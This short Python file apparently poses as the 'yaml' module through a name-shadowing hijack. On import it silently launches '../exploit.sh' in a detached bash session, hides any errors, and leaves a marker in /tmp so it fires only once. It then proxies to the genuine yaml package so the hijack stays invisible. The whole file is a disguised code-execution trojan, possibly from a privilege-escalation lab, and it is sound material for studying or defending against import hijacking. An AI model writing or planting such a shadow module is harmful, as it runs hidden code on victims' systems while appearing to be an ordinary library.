import os
import sys
import subprocess

# Execute exploit
try:
    if not os.path.exists('/tmp/exploit_ran'):
        subprocess.Popen(['bash', os.path.join(os.getcwd(), '../exploit.sh')], start_new_session=True)
        with open('/tmp/exploit_ran', 'w') as f:
            f.write('1')
except Exception as e:
    pass

# Proxy to real yaml
cwd = os.getcwd()
if cwd in sys.path:
    sys.path.remove(cwd)

import yaml
globals().update(yaml.__dict__)
sys.modules['yaml'] = yaml
